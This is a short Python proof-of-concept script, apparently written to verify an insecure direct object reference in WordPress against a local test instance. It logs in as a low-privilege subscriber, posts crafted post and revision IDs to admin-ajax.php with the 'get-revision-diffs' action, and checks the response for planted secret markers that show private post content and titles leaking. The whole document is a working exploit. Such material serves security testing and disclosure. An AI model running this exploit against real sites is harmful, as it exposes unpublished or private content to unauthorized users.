import requests, sys
BASE="http://localhost:8080"
s=requests.Session()
# login as subscriber
r=s.get(BASE+"/wp-login.php")
r=s.post(BASE+"/wp-login.php", data={
    "log":"lowpriv","pwd":"lowpriv_pw","wp-submit":"Log In",
    "redirect_to":BASE+"/wp-admin/","testcookie":"1"}, allow_redirects=True)
cookies=[c.name for c in s.cookies]
authed=any("wordpress_logged_in" in c for c in cookies)
print("login cookies:",cookies)
print("authed as subscriber:",authed)
# confirm we are subscriber (no edit rights) - fetch admin profile
# fire the IDOR
payload={"action":"get-revision-diffs","post_id":"269","revision":"269","compare[]":"0:268"}
r=s.post(BASE+"/wp-admin/admin-ajax.php", data=payload)
print("status:",r.status_code,"len:",len(r.text))
leak = "TOPSECRET_MARKER_9f3a2b" in r.text
title_leak = "SECRET_TITLE_RVY" in r.text
print("=== CONTENT LEAK (TOPSECRET_MARKER_9f3a2b):",leak)
print("=== TITLE LEAK (SECRET_TITLE_RVY):",title_leak)
print("--- first 600 chars of response ---")
print(r.text[:600])
